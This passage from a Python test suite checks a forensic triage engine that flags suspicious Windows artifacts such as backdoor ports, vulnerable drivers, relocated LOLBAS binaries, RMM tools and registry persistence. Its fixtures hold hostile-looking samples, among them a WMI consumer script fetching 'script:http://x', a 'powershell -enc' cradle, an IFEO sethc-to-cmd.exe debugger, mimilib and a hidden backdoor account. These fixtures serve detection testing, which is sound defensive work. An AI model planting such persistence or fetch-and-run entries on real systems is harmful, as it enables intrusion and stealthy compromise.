        {"Pid": 1000, "Name": "p.exe", "Port": 4444, "Address": "0.0.0.0"},   # backdoor port + staged
        {"Pid": 999, "Name": "svc.exe", "Port": 443, "Address": "0.0.0.0"},   # benign
    ])
    _write_lr(results, "Windows.Network.Netstat", [
        {"Pid": 1000, "Name": "p.exe", "Status": "ESTAB", "Raddr.IP": "8.8.8.8", "Raddr.Port": 443},
        {"Pid": 4, "Name": "System", "Status": "ESTAB", "Raddr.IP": "10.0.0.5", "Raddr.Port": 445},
    ])
    _write_lr(results, "Windows.System.Drivers", [
        {"Name": "evil", "DriverName": "C:\\Windows\\Temp\\evil.sys", "IsSigned": False},
        {"Name": "rtcore", "DriverName": "RTCore64.sys", "IsSigned": True},   # known BYOVD
        {"Name": "ok", "DriverName": "C:\\Windows\\System32\\drivers\\ok.sys", "IsSigned": True},
    ])
    _write_lr(results, "Windows.Network.ArpCache", [
        {"AddressFamily": "IPv4", "RemoteAddress": "192.168.1.1", "RemoteMACAddress": "aa-bb-cc-dd-ee-ff"},
        {"AddressFamily": "IPv4", "RemoteAddress": "192.168.1.9", "RemoteMACAddress": "aa-bb-cc-dd-ee-ff"},
    ])
    _write_lr(results, "Windows.System.LoggedInUsers", [
        {"LogonName": "rdpguy", "LogonType": 10}, {"LogonName": "local", "LogonType": 2}])
    _write_lr(results, "Windows.System.Shares", [
        {"Name": "secret$", "Path": "C:\\stage"}, {"Name": "C$", "Path": "C:\\"}])
    _write_lr(results, "Windows.System.LocalAdmins", [
        {"Name": "h\\bob", "SID": "S-1-5-21-1-2-3-1003", "PrincipalSource": "Local"},
        {"Name": "Administrator", "SID": "S-1-5-21-1-2-3-500", "PrincipalSource": "Local"}])
    _write_lr(results, "Windows.Sys.AllUsers", [
        {"Name": "x", "Directory": "C:\\Windows\\Temp\\profile"}])
    _write_lr(results, "Windows.System.DNSCache", [
        {"Name": "www.myexternalip.com.", "Record": "1.2.3.4"},
        {"Name": "windowsupdate.microsoft.com", "Record": "2.2.2.2"}])
    _write_lr(results, "Windows.Persistence.PermanentWMIEvents", [
        {"Namespace": "root/subscription",
         "ConsumerDetails": {"Name": "EvilASEC", "ScriptText": "GetObject('script:http://x')"}},
        {"Namespace": "root/subscription",
         "ConsumerDetails": {"Name": "SCM Event Log Consumer"}},   # benign default
    ])
    _write_lr(results, "Windows.Sys.StartupItems", [
        {"Name": "Run", "OSPath": "HK..\\Run", "Details": "C:\\Users\\Public\\bo.exe"},
    ])
    _write_lr(results, "Windows.System.HostsFile", [
        {"Hostname": "evil.example", "Resolution": "1.2.3.4"},
        {"Hostname": "", "Resolution": None},                       # empty -> ignored
    ])

    ctx = ParserContext(evidence=evidence, out=tmp_path / "JSONs", tools=tmp_path,
                        assets=tmp_path, machine_name="WS01", volume="C", log=None)
    lr.run(ctx)

    # Every activity table gets a per-row `flag` column; client_info (identity) does not.
    svcs = json.loads((tmp_path / "JSONs" / "services.json").read_text(encoding="utf-8"))
    assert isinstance(svcs, list) and "flag" in svcs[0]
    assert "flag" not in json.loads((tmp_path / "JSONs" / "client_info.json").read_text(encoding="utf-8"))[0]
    # the process and socket lists are lr_process_network's table (v0.7.162)
    for gone in ("processes.json", "netstat.json", "listening_ports.json"):
        assert not (tmp_path / "JSONs" / gone).exists()

    susp = json.loads((tmp_path / "JSONs" / "suspicious.json").read_text(encoding="utf-8"))
    # netstat's scope/owner_exe enrichment reaches its findings
    net = [f["fields"] for f in susp["findings"] if f["artifact"] == "netstat"]
    assert net and net[0]["scope"] == "public" and "owner_exe" in net[0]
    flags: set[str] = set()
    for f in susp["findings"]:
        flags.update(f["flag"].split("+"))
    assert {"exec_from_staging", "masquerade", "owner_in_staging", "suspicious_port",
            "vulnerable_driver", "unsigned_driver", "duplicate_mac", "code_consumer",
            "hosts_entry", "rdp_session", "non_default_share", "local_account_admin",
            "nonstandard_profile_path", "recon_or_dyndns"} <= flags
    # benign defaults / rows must NOT appear
    assert all("SCM Event Log Consumer" not in f["detail"] for f in susp["findings"])
    assert all("windowsupdate" not in f["detail"] for f in susp["findings"])
    assert susp["counts"]["high"] >= 6
    assert susp["hostname"] == "WS01"
    # the public-IP conn is only flagged via its staged owner process; the 10.x conn
    # from System (not staged) must not produce a finding
    assert not any(str(f["fields"].get("Raddr.IP", "")).startswith("10.0.0.5")
                   for f in susp["findings"])


def test_handler_liveresponse_netstat_geo_context_and_flags():
    """netstat gets asn/country/origin context columns; only Tor and bulletproof
    ESTAB destinations are flagged -- major clouds stay context-only (0 FP)."""
    from artifact_engine.handlers import win_liveresponse_velociraptor as lr

    class _FakeGeo:
        def __init__(self, m):
            self.m = m

        def lookup(self, ip):
            return self.m.get(ip, ("?", "unknown", ""))

    geo = _FakeGeo({
        "45.147.230.10": ("RU", "hosting", "AS210644 Aeza International Ltd"),   # bulletproof
        "185.220.101.1": ("DE", "tor", "AS1234 Foo"),                            # Tor exit
        "13.107.4.50": ("US", "hosting", "AS8075 Microsoft Corporation"),        # cloud -> context
    })
    sh = {"pid_exe": {}, "geo": geo}

    r1 = {"Pid": 1, "Status": "ESTAB", "Raddr.IP": "45.147.230.10"}
    assert "estab_bulletproof" in lr._flag_netstat(r1, sh)
    assert r1["asn"].startswith("AS210644") and r1["country"] == "RU"

    r2 = {"Pid": 2, "Status": "ESTAB", "Raddr.IP": "185.220.101.1"}
    assert "estab_tor" in lr._flag_netstat(r2, sh)

    r3 = {"Pid": 3, "Status": "ESTAB", "Raddr.IP": "13.107.4.50"}      # cloud: context, no flag
    assert lr._flag_netstat(r3, sh) == "" and r3["asn"].startswith("AS8075") and r3["origin"] == "hosting"

    r4 = {"Pid": 4, "Status": "ESTAB", "Raddr.IP": "10.0.0.5"}         # private: no geo, no flag
    assert lr._flag_netstat(r4, sh) == "" and r4["asn"] == "" and r4["scope"] == "private"

    assert lr._is_bulletproof("AS210644 Aeza International Ltd")
    assert not lr._is_bulletproof("AS8075 Microsoft Corporation")


def test_handler_rmm_detects_from_amcache(tmp_path):
    """RMM binaries are matched from Amcache by exact filename or install-path
    substring; unrelated files are ignored."""
    import csv as _csv

    import yaml as _yaml

    from artifact_engine.handlers import win_exec_hunt
    (tmp_path / "assets").mkdir()
    (tmp_path / "assets" / "rmm_tools.yaml").write_text(_yaml.safe_dump({"tools": [
        {"name": "AnyDesk", "files": ["anydesk.exe"], "paths": ["\\anydesk"]},
        {"name": "ScreenConnect", "files": [], "paths": ["\\screenconnect"]},
    ]}), encoding="utf-8")
    exe = tmp_path / "C" / "CSVs" / "Execution"
    exe.mkdir(parents=True)
    with (exe / "art_amcache_associated_files.csv").open("w", encoding="utf-8", newline="") as fh:
        w = _csv.DictWriter(fh, fieldnames=["Name", "FullPath", "SHA1", "FileKeyLastWriteTimestamp"])
        w.writeheader()
        w.writerow({"Name": "AnyDesk.exe", "FullPath": "C:\\Users\\x\\Downloads\\AnyDesk.exe",
                    "SHA1": "abc", "FileKeyLastWriteTimestamp": "2026-06-18 10:00:00"})   # filename
        w.writerow({"Name": "svc.exe", "FullPath": "C:\\Program Files\\ScreenConnect Client\\svc.exe",
                    "SHA1": "def", "FileKeyLastWriteTimestamp": "2026-06-18 10:01:00"})    # path
        w.writerow({"Name": "notepad.exe", "FullPath": "C:\\Windows\\notepad.exe",
                    "SHA1": "ghi", "FileKeyLastWriteTimestamp": ""})                       # benign
    ctx = ParserContext(evidence=tmp_path / "C", out=tmp_path / "C" / "CSVs" / "Detections",
                        tools=tmp_path, assets=tmp_path / "assets", machine_name="h", volume="C", log=None)
    win_exec_hunt.run(ctx)
    rows = list(_csv.DictReader((tmp_path / "C" / "CSVs" / "Detections" / "alert_rmm.csv").open(encoding="utf-8")))
    # Amcache FileKeyLastWriteTimestamp: EZ tools render UTC and this engine
    # passes no --dt offset, so the column declares `_utc`
    assert "first_seen_utc" in rows[0]
    assert {r["tool"] for r in rows} == {"AnyDesk", "ScreenConnect"}   # notepad excluded
    ad = [r for r in rows if r["tool"] == "AnyDesk"][0]
    assert ad["match"] == "anydesk.exe" and "Downloads" in ad["path"] and ad["sha1"] == "abc"


def test_handler_rmm_selfgates(tmp_path):
    import pytest
    import yaml as _yaml

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_exec_hunt
    ctx = ParserContext(evidence=tmp_path, out=tmp_path / "o", tools=tmp_path, assets=tmp_path,
                        machine_name="h", volume="C", log=None)
    with pytest.raises(HandlerSkip):                       # no rmm_tools.yaml
        win_exec_hunt.run(ctx)
    (tmp_path / "rmm_tools.yaml").write_text(
        _yaml.safe_dump({"tools": [{"name": "X", "files": ["x.exe"]}]}), encoding="utf-8")
    with pytest.raises(HandlerSkip):                       # list present but no Amcache output
        win_exec_hunt.run(ctx)


def test_handler_byovd_matches_amcache_sha1(tmp_path):
    """BYOVD: Amcache SHA1 matched against the LOLDrivers set; malicious sorts first,
    a renamed sample keeps its on-disk name, and a 0000-prefixed SHA1 still matches."""
    import csv as _csv
    import json as _json

    from artifact_engine.handlers import win_exec_hunt
    (tmp_path / "assets").mkdir()
    (tmp_path / "assets" / "loldrivers_hashes.json").write_text(_json.dumps({"hashes": {
        "a" * 40: {"n": "RTCore64.sys", "c": "vulnerable"},
        "b" * 40: {"n": "evil.sys", "c": "malicious"},
    }}), encoding="utf-8")
    exe = tmp_path / "C" / "CSVs" / "Execution"
    exe.mkdir(parents=True)
    with (exe / "art_amcache_associated_files.csv").open("w", encoding="utf-8", newline="") as fh:
        w = _csv.DictWriter(fh, fieldnames=["Name", "FullPath", "SHA1", "FileKeyLastWriteTimestamp"])
        w.writeheader()
        w.writerow({"Name": "svchost.sys", "FullPath": "C:\\Windows\\Temp\\svchost.sys",
                    "SHA1": "B" * 40, "FileKeyLastWriteTimestamp": "2026-06-18 10:00:00"})   # malicious, renamed
        w.writerow({"Name": "RTCore64.sys", "FullPath": "C:\\Windows\\System32\\drivers\\RTCore64.sys",
                    "SHA1": "0000" + "a" * 40, "FileKeyLastWriteTimestamp": ""})             # vulnerable, prefixed
        w.writerow({"Name": "ok.sys", "FullPath": "C:\\Windows\\System32\\ok.sys",
                    "SHA1": "1234", "FileKeyLastWriteTimestamp": ""})                        # benign
    ctx = ParserContext(evidence=tmp_path / "C", out=tmp_path / "C" / "CSVs" / "Detections",
                        tools=tmp_path, assets=tmp_path / "assets", machine_name="h", volume="C", log=None)
    win_exec_hunt.run(ctx)
    rows = list(_csv.DictReader((tmp_path / "C" / "CSVs" / "Detections" / "alert_byovd.csv").open(encoding="utf-8")))
    # Amcache FileKeyLastWriteTimestamp: EZ tools render UTC and this engine
    # passes no --dt offset, so the column declares `_utc`
    assert "first_seen_utc" in rows[0]
    assert [r["category"] for r in rows] == ["malicious", "vulnerable"]      # malicious first
    assert rows[0]["known_driver"] == "evil.sys" and rows[0]["amcache_name"] == "svchost.sys"   # renamed
    assert rows[1]["known_driver"] == "RTCore64.sys" and rows[1]["sha1"] == "a" * 40            # 0000 stripped


def test_handler_lolbas_flags_staging_relocation(tmp_path):
    """A LOLBAS binary in a staging dir is flagged; the same binary in System32 and a
    non-LOLBAS binary in staging are not."""
    import csv as _csv

    import yaml as _yaml

    from artifact_engine.handlers import win_exec_hunt
    (tmp_path / "assets").mkdir()
    (tmp_path / "assets" / "lolbas.yaml").write_text(
        _yaml.safe_dump({"binaries": ["certutil.exe", "mshta.exe"]}), encoding="utf-8")
    exe = tmp_path / "C" / "CSVs" / "Execution"
    exe.mkdir(parents=True)
    with (exe / "art_amcache_associated_files.csv").open("w", encoding="utf-8", newline="") as fh:
        w = _csv.DictWriter(fh, fieldnames=["Name", "FullPath", "SHA1", "FileKeyLastWriteTimestamp"])
        w.writeheader()
        w.writerow({"Name": "certutil.exe", "FullPath": "C:\\Users\\x\\AppData\\Local\\Temp\\certutil.exe",
                    "SHA1": "a", "FileKeyLastWriteTimestamp": "2026-06-18 10:00:00"})    # relocated -> flag
        w.writerow({"Name": "certutil.exe", "FullPath": "C:\\Windows\\System32\\certutil.exe",
                    "SHA1": "b", "FileKeyLastWriteTimestamp": ""})                       # in place -> no flag
        w.writerow({"Name": "notepad.exe", "FullPath": "C:\\Users\\x\\Downloads\\notepad.exe",
                    "SHA1": "c", "FileKeyLastWriteTimestamp": ""})                       # not LOLBAS -> no flag
    ctx = ParserContext(evidence=tmp_path / "C", out=tmp_path / "C" / "CSVs" / "Detections",
                        tools=tmp_path, assets=tmp_path / "assets", machine_name="h", volume="C", log=None)
    win_exec_hunt.run(ctx)
    rows = list(_csv.DictReader((tmp_path / "C" / "CSVs" / "Detections" / "alert_lolbas.csv").open(encoding="utf-8")))
    # Amcache FileKeyLastWriteTimestamp: EZ tools render UTC and this engine
    # passes no --dt offset, so the column declares `_utc`
    assert "first_seen_utc" in rows[0]
    assert len(rows) == 1 and rows[0]["binary"] == "certutil.exe" and "Temp" in rows[0]["path"]


# --- registry persistence (win_persistence): a fake python-registry hive so the
#     ASEP scan logic is exercised without a binary hive fixture (as win_systeminfo
#     hive reads are only smoke-tested, real parsing has no fixture) --------------
class _FakeVal:
    def __init__(self, name, value):
        self._n, self._v = name, value

    def name(self):
        return self._n

    def value(self):
        return self._v


class _FakeKey:
    def __init__(self, name="", values=None, subkeys=None):
        self._name = name
        self._values = [_FakeVal(n, v) for n, v in (values or {}).items()]
        self._subs = subkeys or []

    def name(self):
        return self._name

    def values(self):
        return self._values

    def subkeys(self):
        return list(self._subs)

    def subkey(self, name):
        for s in self._subs:
            if s.name() == name:
                return s
        raise KeyError(name)


class _FakeReg:
    def __init__(self, tree):
        self._tree = tree

    def open(self, path):
        if path in self._tree:
            return self._tree[path]
        raise KeyError(path)


def _recmd_row(category, key, value, data, written="2026-01-02 03:04:05.1234567", root="ROOT"):
    return {"Category": category, "KeyPath": root + "\\" + key, "ValueName": value,
            "ValueData": data, "LastWriteTimestamp": written}


def test_handler_persistence_rows_flag_asep_deviations():
    # RECmd's batch rows (Category = technique) as art_reg_persistence rows: the
    # flags need no list of a Windows version's defaults (v0.7.211).
    from artifact_engine.handlers import win_persistence as wp
    sw = [
        _recmd_row("run", r"Microsoft\Windows\CurrentVersion\Run", "Updater",
                   r"C:\Program Files\App\upd.exe"),
        _recmd_row("run", r"Microsoft\Windows\CurrentVersion\Run", "Evil",
                   r"C:\Users\jdoe\AppData\Local\Temp\evil.exe"),
        _recmd_row("winlogon_userinit", r"Microsoft\Windows NT\CurrentVersion\Winlogon",
                   "Userinit", r"C:\Windows\system32\userinit.exe,C:\Users\jdoe\evil.exe"),
        _recmd_row("winlogon_shell", r"Microsoft\Windows NT\CurrentVersion\Winlogon",
                   "Shell", "explorer.exe"),
        _recmd_row("appinit_dlls", r"Microsoft\Windows NT\CurrentVersion\Windows",
                   "AppInit_DLLs", r"C:\bad\inject.dll"),
        _recmd_row("ifeo_debugger", r"Microsoft\Windows NT\CurrentVersion\Image File "
                   r"Execution Options\sethc.exe", "Debugger", r"C:\Windows\System32\cmd.exe"),
        _recmd_row("netsh_helper", r"Microsoft\NetSh", "ifmon", "ifmon.dll"),
        _recmd_row("netsh_helper", r"Microsoft\NetSh", "evil", r"C:\ProgramData\x\h.dll"),
        _recmd_row("credential_provider", r"Microsoft\Windows\CurrentVersion\Authentication"
                   r"\Credential Providers\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}", "(default)",
                   "PasswordProvider"),
    ]
    rows = wp._rows(sw, "SOFTWARE", r"HKLM\SOFTWARE", "")

    def flag(tech, needle=""):
        return [r[3] for r in rows if r[0] == tech and needle in r[2]]

    assert flag("run", "Temp") == ["yes"] and flag("run", "upd.exe") == [""]
    assert flag("winlogon_userinit") == ["yes"] and flag("winlogon_shell") == [""]
    assert flag("appinit_dlls") == ["yes"] and flag("ifeo_debugger") == ["yes"]
    assert flag("netsh_helper", "ifmon") == [""] and flag("netsh_helper", "ProgramData") == ["yes"]
    assert flag("credential_provider") == [""]          # listed: a CLSID names no program
    run = next(r for r in rows if "upd.exe" in r[2])
    assert run[1] == r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater"
    assert run[5] == "2026-01-02 03:04:05"


def test_handler_persistence_reads_the_control_set_in_use_only():
    from artifact_engine.handlers import win_persistence as wp
    root = "CsiTool-CreateHive-{0}"            # a hive's root key need not be ROOT
    sy = [
        _recmd_row("control_set", "Select", "Current", "2", root=root),
        _recmd_row("lsa_package", r"ControlSet001\Control\Lsa", "Security Packages",
                   "mimilib", root=root),
        _recmd_row("lsa_package", r"ControlSet002\Control\Lsa", "Security Packages",
                   '"" kerberos', root=root),
        _recmd_row("bootexecute", r"ControlSet002\Control\Session Manager", "BootExecute",
                   r"autocheck autochk /q /v * C:\Windows\x.exe", root=root),
        _recmd_row("bootexecute", r"ControlSet002\Control\Session Manager",
                   "PendingFileRenameOperations", r"\??\C:\Windows\Temp\a.tmp", root=root),
        _recmd_row("bootexecute", r"ControlSet002\Control\Session Manager", "BootExecute",
                   "autocheck autochk *", root=root),
    ]
    rows = wp._rows(sy, "SYSTEM", r"HKLM\SYSTEM", "")
    assert [r[0] for r in rows] == ["lsa_package", "bootexecute", "bootexecute", "bootexecute"]
    lsa = rows[0]
    assert lsa[1] == r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages"
    assert lsa[3] == ""                                 # the set in use holds no mimilib
    # a foreign boot command; an installer's rename; Windows' own autocheck
    assert [r[3] for r in rows[1:]] == ["yes", "", ""]


def test_handler_persistence_user_hives_and_com_servers():
    from artifact_engine.handlers import win_persistence as wp
    uc = [
        _recmd_row("class_hijack", r"ms-settings\shell\open\command", "(default)",
                   r"C:\Users\jdoe\a.exe"),
        _recmd_row("com_hijack", r"CLSID\{0}\InprocServer32", "(default)",
                   r"C:\Users\jdoe\AppData\Local\Microsoft\OneDrive\x.dll"),
        _recmd_row("com_hijack", r"CLSID\{1}\InprocServer32", "(default)",
                   r"C:\Users\jdoe\AppData\Local\Temp\x.dll"),
    ]
    rows = wp._rows(uc, "USRCLASS", r"HKU\jdoe\Classes", "jdoe")
    # a profile registers thousands of COM servers: only one in a staging folder is listed
    assert [(r[0], r[3], r[4]) for r in rows] == [("class_hijack", "yes", "jdoe"),
                                                  ("com_hijack", "yes", "jdoe")]
    nt = [_recmd_row("startup_approved", r"Software\Microsoft\Windows\CurrentVersion\Explorer"
                     r"\StartupApproved\Run", "Updater", "03-00-00-00-00-00-00-00-00-00-00-00")]
    # Task Manager's switch, read: the Run entry is there but turned off
    assert wp._rows(nt, "NTUSER", r"HKU\jdoe", "jdoe")[0][2] == "disabled"


def test_handler_persistence_flags_that_need_no_version_defaults():
    from artifact_engine.handlers import win_persistence as wp
    f = wp._flag
    assert f("ntds_extension", "DirectoryServiceExtPt", r"%systemroot%\system32\ntdsa.dll",
             "SYSTEM") == ""                            # a domain controller's own
    assert f("ntds_extension", "LsaDbExtPt", r"C:\ProgramData\x.dll", "SYSTEM") == "yes"
    assert f("hidden_account", "svc_backdoor", "0", "SOFTWARE") == "yes"
    assert f("safeboot_shell", "AlternateShell", "cmd.exe", "SYSTEM") == ""
    assert f("safeboot_shell", "AlternateShell", r"C:\x\evil.exe", "SYSTEM") == "yes"
    assert f("file_handler", "(default)", '"%1" %*', "SOFTWARE") == ""
    assert f("file_handler", "(default)", r'C:\x\evil.exe "%1" %*', "SOFTWARE") == "yes"
    assert f("ifeo_globalflag", "GlobalFlag", "0x200", "SOFTWARE") == "yes"
    assert f("ifeo_globalflag", "GlobalFlag", "2", "SOFTWARE") == ""
    assert f("startup_folder", "Startup", r"%USERPROFILE%\AppData\Roaming\Microsoft\Windows"
             r"\Start Menu\Programs\Startup", "NTUSER") == ""
    assert f("startup_folder", "Startup", r"C:\ProgramData\x", "NTUSER") == "yes"
    assert f("winlogon_shell", "Shell", "explorer.exe", "NTUSER") == "yes"    # per user: odd
    assert wp._startup_state("03 00 00 00") == "disabled"


def test_the_persistence_batch_names_only_techniques_the_handler_knows():
    import yaml

    from artifact_engine.config import DATA_DIR
    from artifact_engine.handlers import win_persistence as wp
    batch = yaml.safe_load((DATA_DIR / "assets" / "recmd" / wp.BATCH).read_text("utf-8"))
    cats = {k["Category"] for k in batch["Keys"]}
    known = (wp._PRESENCE | wp._PATHS | wp._COMMANDS | {t for t, _v in wp._FIXED}
             | {"control_set", "winlogon_userinit", "winlogon_shell", "lsa_package",
                "bootexecute", "winlogon_hijack", "appinit_dlls", "ifeo_globalflag",
                "file_handler", "startup_folder", "shim_database", "hidden_account",
                "startup_approved", "credential_provider", "explorer_addin", "amsi_provider",
                "office_addin", "browser_extension", "proxy_pac"})
    assert cats <= known, cats - known
    # what win_sigma reads as commands is still there
    assert {"run", "winlogon_shell", "winlogon_userinit", "logon_script", "ifeo_debugger",
            "cmd_autorun", "active_setup"} <= cats
    # services and tasks have their own tables
    paths = " ".join(k["KeyPath"].lower() for k in batch["Keys"])
    assert "taskcache" not in paths and "services\\*\\imagepath" not in paths


def test_handler_persistence_predicates():
    from artifact_engine.handlers.win_persistence import (
        _flag_shell,
        _flag_userinit,
        _lsa_unknown,
        _run_suspicious,
    )
    assert _flag_userinit(r"C:\Windows\system32\userinit.exe,") == ""
    assert _flag_userinit(r"C:\Windows\system32\userinit.exe,C:\x\evil.exe") == "yes"
    assert _flag_shell("explorer.exe") == "" and _flag_shell(r"explorer.exe,C:\x\evil.exe") == "yes"
    assert _run_suspicious(r"C:\Windows\System32\svchost.exe") == ""
    assert _run_suspicious(r"C:\Users\x\AppData\Local\Temp\a.exe") == "yes"   # staging
    assert _run_suspicious("powershell -enc AAAA") == "yes"                    # download cradle
    assert _lsa_unknown("mimilib") and not _lsa_unknown("kerberos")


def test_handler_persistence_selfgates(tmp_path):
    import pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_persistence
    with pytest.raises(HandlerSkip):                        # no hives at all
        win_persistence.run(_ctx(tmp_path, tmp_path / "Detections"))
    assert not (tmp_path / "Detections" / "art_reg_persistence.csv").exists()


def test_handler_liveresponse_skips_without_results(tmp_path):
    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_liveresponse_velociraptor as lr
    evidence = tmp_path / "C"
    evidence.mkdir()
    ctx = ParserContext(evidence=evidence, out=tmp_path / "JSONs", tools=tmp_path,
                        assets=tmp_path, machine_name="h", volume="C", log=None)
    raised = False
    try:
        lr.run(ctx)
    except HandlerSkip:
        raised = True
    assert raised
    assert not (tmp_path / "JSONs").exists()


def test_handler_liveresponse_skips_vss(tmp_path):
    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_liveresponse_velociraptor as lr
    ctx = ParserContext(evidence=tmp_path / "C", out=tmp_path / "JSONs", tools=tmp_path,
                        assets=tmp_path, machine_name="h", volume="VSS1", log=None)
    raised = False
    try:
        lr.run(ctx)
    except HandlerSkip:
        raised = True
    assert raised


def test_collect_volumes_single_live(tmp_path):
    """A machine has exactly one live volume (VSS are separate machines now)."""
    from artifact_engine.core.detector import _collect_volumes
    vols = _collect_volumes(tmp_path / "C", "windows")
    assert [v.name for v in vols] == ["C"] and vols[0].is_live
    assert [v.name for v in _collect_volumes(tmp_path, "linux")] == ["live"]


def test_detect_weblogs_drop_folder(tmp_path):
    from artifact_engine.config import Config
    from artifact_engine.core.detector import detect_machines
    from artifact_engine.registry import load_profiles

    cfg = Config()
    profiles = load_profiles(cfg.all_profile_dirs)     # bundled, incl. weblogs
    drop = tmp_path / "weblogs-www.client.com"
    (drop / "vhost1").mkdir(parents=True)
    (drop / "access.log").write_text("x\n", encoding="utf-8")
    (tmp_path / "weblogs-empty").mkdir()               # empty -> not a machine
    (tmp_path / "otracarpeta").mkdir()
    (tmp_path / "otracarpeta" / "access.log").write_text("x\n", encoding="utf-8")

    ms = detect_machines(tmp_path, profiles)
    assert [(m.name, m.os, m.collector) for m in ms] == \
        [("weblogs-www.client.com", "linux", "weblogs")]
    # the web parsers apply to it (no `requires`), and the machine path is the drop
    assert ms[0].path == drop


def test_detect_evtx_drop_and_stage_logs(tmp_path):
    """A loose `evtx[-label]` folder of event logs becomes its own Windows machine,
    and its logs are staged into the winevt/Logs layout the whole EVTX toolchain is
    wired to -- so the 17 event-log parsers apply to it unchanged."""
    from artifact_engine.config import Config
    from artifact_engine.core.detector import (
        _EVTX_LOGS_SUBPATH,
        detect_machines,
        prepare_evtx_drops,
    )
    from artifact_engine.registry import load_parsers, load_profiles

    cfg = Config()
    profiles = load_profiles(cfg.all_profile_dirs)
    drop = tmp_path / "evtx-caso"
    (drop / "sub").mkdir(parents=True)
    (drop / "Security.evtx").write_bytes(b"ElfFile\x00")
    (drop / "sub" / "System.evtx").write_bytes(b"ElfFile\x00")     # nested is collected too
    (drop / "notes.txt").write_text("x", encoding="utf-8")         # non-evtx ignored
    (tmp_path / "evtx-empty").mkdir()                              # no .evtx -> not a machine

    ms = detect_machines(tmp_path, profiles, avoid_vss=cfg.avoid_vss)
    assert [(m.name, m.os, m.collector) for m in ms] == [("evtx-caso", "windows", "evtx")]
    assert ms[0].path == drop and ms[0].volumes[0].path == drop

    prepare_evtx_drops(ms)
    logs = drop / _EVTX_LOGS_SUBPATH
    assert {p.name for p in logs.glob("*.evtx")} == {"Security.evtx", "System.evtx"}
    # each log now exists EXACTLY ONCE: the staged hard link is a second name for the
    # same bytes, so dropping the original name duplicates nothing away
    assert not (drop / "Security.evtx").exists() and not (drop / "sub" / "System.evtx").exists()
    assert [p.relative_to(drop).parts[0] for p in drop.rglob("*.evtx")] == ["Windows"] * 2
    assert (drop / "notes.txt").is_file()      # only *.evtx is touched
    assert (drop / "sub").is_dir()             # emptied dirs are kept, not pruned
    # the per-channel + whole-folder parsers now apply to the drop
    # what the run queues for it (scheduler) and does not skip as "artifact missing" (runner)
    from artifact_engine.core.scheduler import _applicable
    ids = {p.id for p in _applicable(ms[0], load_parsers(cfg.all_parser_dirs))
           if all((ms[0].volumes[0].path / r).exists() for r in p.requires)}
    assert {"art_evtx_security", "art_evtx_system", "alert_hayabusa_timeline"} <= ids
    assert "chainsaw_sigma" not in ids                 # removed in v0.7.161
    assert "deepblue" not in ids                # removed in v0.7.131

    # re-running is idempotent: no duplicates, no re-staging, still ONE evtx machine
    # (the synthetic Windows/System32 must not make the drop look like a KAPE image)
    prepare_evtx_drops(ms)
    assert len(list(logs.glob("*.evtx"))) == 2
    again = detect_machines(tmp_path, profiles, avoid_vss=cfg.avoid_vss)
    assert [(m.name, m.collector) for m in again] == [("evtx-caso", "evtx")]


def test_evtx_staging_never_removes_an_unstaged_original(tmp_path):
    """The prune is only ever a de-duplication: an original is removed solely once
    its bytes are provably at the staged path. A basename collision (a drop mixing
    two hosts) is never staged, so that file must survive untouched -- deleting it
    would destroy the one copy of an event log."""
    from artifact_engine.core.detector import _EVTX_LOGS_SUBPATH, Machine, Volume, prepare_evtx_drops

    drop = tmp_path / "evtx-mixed"
    (drop / "hostA").mkdir(parents=True)
    (drop / "hostB").mkdir()
    (drop / "hostA" / "Security.evtx").write_bytes(b"ElfFile\x00A")
    (drop / "hostB" / "Security.evtx").write_bytes(b"ElfFile\x00B")   # same basename
    m = Machine("evtx-mixed", "windows", "evtx", "evtx", drop, "src",
                [Volume("C", drop, True)])

    prepare_evtx_drops([m])
    logs = drop / _EVTX_LOGS_SUBPATH
    assert len(list(logs.glob("*.evtx"))) == 1          # only the first was staged
    # exactly one of the two originals was consumed; the colliding one is untouched
    left = sorted(p for p in drop.rglob("Security.evtx") if logs not in p.parents)
    assert len(left) == 1 and left[0].read_bytes() == b"ElfFile\x00B"


def test_evtx_drop_named_before_consolidation_so_outputs_agree(tmp_path):
    """The drop is renamed to its real host as soon as parsing is done, so EVERY
    per-machine output carries that one name. It used to be renamed in phase 5, which
    left report.txt and <machine>.db under the folder name while run-summary and the
    lateral graph already used the host -- one drop with two names in one run."""
    import csv as _csv
    import json as _json

    from artifact_engine.core import report, scheduler
    from artifact_engine.core.detector import assign_display_names, name_evtx_drops
    from artifact_engine.core.runner import ParserRun

    drop = tmp_path / "evtx-caso"
    logs = drop / "CSVs" / "EventLogs"
    logs.mkdir(parents=True)
    with (logs / "art_evtx_security.csv").open("w", encoding="utf-8", newline="") as fh:
        w = _csv.DictWriter(fh, fieldnames=["TimeCreated", "EventId", "Computer"])
        w.writeheader()
        for _ in range(3):
            w.writerow({"TimeCreated": "2026-06-18 10:00:00", "EventId": "4624",
                        "Computer": "PCB.corp"})          # FQDN -> short form wins
    m = Machine("evtx-caso", "windows", "evtx", "evtx", drop, "evtx-caso",
                [Volume("evtx-caso", drop, True)])
    assign_display_names([m])
    runs = [ParserRun("art_evtx_security", "evtx-caso", "ok", 1.0)]

    assert [x.name for x in name_evtx_drops([m])] == ["PCB"]   # renamed, and reported
    assign_display_names([m])
    scheduler.write_manifests([(m, runs)])
    consolidate.build(m, emit_db=True, emit_xlsx=False)
    report.build(m, runs)
    summary = report.build_run_summary(tmp_path, [(m, runs)])

    assert m.display == "PCB"
    assert (drop / "PCB.db").is_file() and not (drop / "evtx-caso.db").exists()
    assert _json.loads((drop / "run.json").read_text(encoding="utf-8"))["machine"] == "PCB"
    assert "Machine  : PCB" in (drop / "report.txt").read_text(encoding="utf-8")
    assert summary["per_machine"][0]["machine"] == "PCB"
    # idempotent: a second pass (e.g. `aeng lateral` re-detecting) renames nothing
    assert name_evtx_drops([m]) == []


def test_detect_liveresponse_only_acquisition(tmp_path):
    """A Velociraptor LiveResponse shipped WITHOUT KAPE artifacts matches no profile
    and would be dropped silently. It must be recovered as its own `-LR` machine,
    while a host that HAS both KAPE + LiveResponse stays a single machine (the LR is
    attached via has_lr, never a duplicate)."""
    from artifact_engine.config import Config
    from artifact_engine.core.detector import assign_display_names, detect_machines
    from artifact_engine.registry import load_profiles

    cfg = Config()
